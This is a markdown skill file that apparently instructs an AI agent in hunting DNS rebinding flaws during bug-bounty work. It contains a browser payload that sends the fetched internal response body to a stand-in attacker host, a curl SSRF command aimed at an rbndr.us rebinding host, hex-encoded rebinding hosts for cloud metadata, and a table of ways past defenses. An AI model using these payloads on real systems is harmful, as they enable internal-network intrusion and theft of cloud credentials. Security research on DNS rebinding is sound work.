---
name: hunt-dns-rebinding
sources: github, hackerone_public, portswigger_research
description: "Hunt DNS rebinding — same-origin policy bypass by pointing a hostname at two different IPs across TTL (attacker IP on first lookup, target internal IP on second). Enables: SSRF past SSRF allowlists, browser-based access to internal services (kubelet, metadata, admin panels), IPv6/IPv4 rebinding, RTC (realtime) variants, DNS pinning bypasses. Use when a target has an SSRF with hostname allowlist, a link-preview/image-fetch/headless-browser feature, or browser-side access to internal resources."
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-DNS-REBINDING — Same-Origin Bypass via Dual-Answer DNS

## Crown Jewel Targets

DNS rebinding converts "browser runs attacker JS" into "browser talks to internal network as a trusted origin". Highest-value targets:

- **SSRF with hostname allowlist** — allowlist checks the DNS-resolved IP at one moment; rebinding makes the second fetch resolve to internal
- **Headless-browser / link-preview features** — the browser fetch is the rebinding victim; internal services reached from a trusted context
- **Internal admin panels on known ports** — 8080/9090/3000 etc., reachable only via rebinding from a victim browser
- **Kubernetes API / metadata services** — if the app's fetcher runs on a pod, rebinding the app's fetch to 169.254.169.254 or kube-api
- **OAuth flows with dynamic redirect** — if the app fetches to an attacker-hostname that later rebinds
- **IoT/local device panels** — a browser on the LAN (or app JS) that rebinds to 192.168.x.x

## Attack Surface Signals

```
SSRF feature with hostname allowlist (blocks raw IPs)
"Fetch URL / preview link / unfurl / screenshot website" endpoints
Headless browser rendering of user-supplied URLs
User-controlled domains that get DNS-resolved server-side or in-browser
A CORS/SSRF filter that blocks IPs but allows arbitrary hostnames
Any fetch whose result is reflected into a response the attacker can read
```

## Step-by-Step Hunting Methodology

1. **Confirm the allowlist is hostname-based, not IP-based.** Send `http://127.0.0.1` → blocked. Send `http://evil.attacker.com` (attacker IP) → allowed? If hostnames pass but IPs are blocked, rebinding applies.

2. **Set up a rebinding DNS service.** Options:
   - **Rebind authoritative nameserver** (e.g., 1u.ms, rebind.network, lock.cmpxchg8b.com, rbndr.us) — they serve alternating A records: first answer = attacker public IP, second answer (same TTL) = 127.0.0.1 or an internal IP.
   - **Your own nameserver** with a low TTL (0-5s) and two A records that alternate per query.
   - **rbndr style:** `7f000001.7f000001.rbndr.us` resolves 127.0.0.1 (hex-encoded IP in the subdomain).

3. **Validate resolution flip in-browser.** From a victim-context fetch (or your own headless browser), confirm the same hostname resolves to your IP on the first lookup and 127.0.0.1/internal on the second.

4. **Trigger the double-fetch.** Most flows naturally re-resolve: the SSRF feature fetches once (allowlist check) then fetches again to actually read the content (second resolution = internal). Browser-based flows re-resolve because the browser revalidates DNS after TTL expiry or on each top-level navigation.

5. **Exfiltrate the internal response.** The classic pattern: internal service responds to the "trusted" rebinding origin, and the response is rendered/reflected into the attacker-readable page. If you can't read the body, use:
   - Timing (internal port open = faster/slower)
   - Error-based differences (fetch of a live internal service errors differently)
   - WebSocket connect to internal port

6. **Probe common internal targets once the origin is trusted:**
   ```
   http://<rebind-host>:8080/  (admin panels)
   http://<rebind-host>:9090/  (prometheus)
   http://<rebind-host>:10250/ (kubelet)
   http://<rebind-host>:2379/  (etcd)
   http://<rebind-host>:3000/  (grafana/dev)
   http://169.254.169.254/latest/meta-data/  (cloud metadata via rebind)
   ```

7. **Bypass DNS pinning defenses** (see bypass table) with RTC variants or `Connection` header tricks.

## Payload & Detection Patterns

```html
<!-- Classic rebinding exfil page: hostname flips attacker→internal -->
<img src="http://attacker-host.rebind.com/flag" onerror="steal()">
<iframe src="http://attacker-host.rebind.com/"></iframe>
<script>
// re-fetch after TTL; second resolution hits internal
fetch('http://attacker-host.rebind.com/')
  .then(r => r.text())
  .then(body => new Image().src = '//attacker/?b=' + btoa(body));
</script>
```

```bash
# SSRF-triggered rebinding (allowlist passes hostname, second fetch goes internal)
curl -s "https://target.com/fetch?url=http://7f000001.7f000001.rbndr.us:8080/"

# hex-encoded IP rebinding hosts (rbndr.us / lock.cmpxchg8b.com)
# 127.0.0.1  → 7f000001.7f000001.rbndr.us
# 169.254.169.254 → a9fea9fe.rbndr.us
# 10.0.0.1   → 0a000001.rbndr.us
```

## Common Root Causes

1. **SSRF allowlist validates a hostname only at first resolution** and re-fetches later without revalidating — the second resolution is the rebinding target.
2. **The browser trusts the origin after the FIRST successful load** — subsequent same-origin fetches to the same hostname (now rebinding to internal) carry the trusted-origin flag.
3. **DNS pinning** is on by default in some browsers but absent/defeatable in others; servers that honor fresh TTLs with low TTL are exposed.
4. **Headless browsers / link previews** resolve and render user-supplied URLs without an SSRF layer at all — rebinding is trivial.
5. **`Connection` header / keep-alive semantics** cause the same TCP connection to be reused across rebinding, defeating per-request IP checks.
6. **Missing IP-based SSRF validation** entirely (only hostname regex checked).

## Bypass Techniques

| Defense | Bypass |
|---------|--------|
| DNS pinning (browser caches first IP) | Low-TTL records; force second resolution via TTL expiry; RTC variant (rebinding time-change) that uses 0s TTL |
| IP allowlist that blocks private ranges | Rebinding flips a PUBLIC-allowlisted name to a private IP AFTER the check |
| Block raw IPs in SSRF | Hostnames are allowed — use rebinding to reach private IPs without ever sending a literal private IP |
| CORS blocks reading the response | Use the internal service's own CORS (many admin panels allow `*`) or exfil via timing/error side channels |
| Per-request IP re-validation | Break it with `Connection: close` or HTTP/1.1 keep-alive reuse where validation and fetch share one connection |
| IPv4 rebinding blocked | Use IPv6 AAAA records with rebinding (dual-stack services listen on IPv6; many filters forget ::1/fe80::) |
| Check single lookup only | Real-time Communications (RTC) rebinding — force a *second* lookup between validation and fetch by making the fetch happen on a new connection after TTL |

## Gate 0 Validation

1. **Does a real victim-context fetch actually reach an internal service?** Show the rebinding hostname resolving to an internal IP in the same context that makes the request, and demonstrate a response/effect you could not get by direct IP.
2. **Is the internal target valuable?** Rebinding to a generic admin panel is High; rebinding to cloud metadata (169.254.169.254) or kubelet is Critical. If the reachable resource is benign, downgrade.
3. **Can it be reproduced reliably?** DNS behavior varies by resolver/cache. Reproduce with the same resolver the victim uses (test from the app's network context).
4. **Exfil primitive:** how do you read the internal response? Must be demonstrated (reflection into response, error oracle, or timing oracle), not assumed.

## Real Impact Examples

**SSRF allowlist bypass → cloud metadata:** An image-fetch API allowed any hostname but blocked IPs. Attacker used a rebinding domain; the first fetch passed the allowlist, the second resolved to 169.254.169.254 and returned IAM credentials. Critical.

**Headless-browser preview → internal admin panel:** A "preview this link" feature rendered user URLs in a headless browser. Rebinding made the preview browser load an internal admin panel, whose session-less responses (no auth) were captured as screenshots/HTML by the attacker. High.

## Related Skills & Chains

- **`hunt-ssrf`** — DNS rebinding is an SSRF evasion technique; use it when the SSRF filters IPs but allows hostnames, or when the fetch is in-browser.
- **`hunt-ssrf-cloud`** — rebinding straight to 169.254.169.254 metadata is the highest-severity chain (IAM credentials → cloud compromise).
- **`hunt-lfi`** — if the internal service serves files (e.g., an internal artifact server), rebinding + LFI-like reads chain.
- **`triage-validation`** — prove the DNS flip occurs in the victim context; a rebinding that only works against your own resolver may not work against the app's resolver.

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (rebinding host, DNS records, victim-context fetch, internal target reached) to the subagent.
2. The subagent must independently re-verify the DNS flip (two lookups yield different IPs) and reproduce the internal access — not restate the hypothesis.
3. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate the callback before logging.
4. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


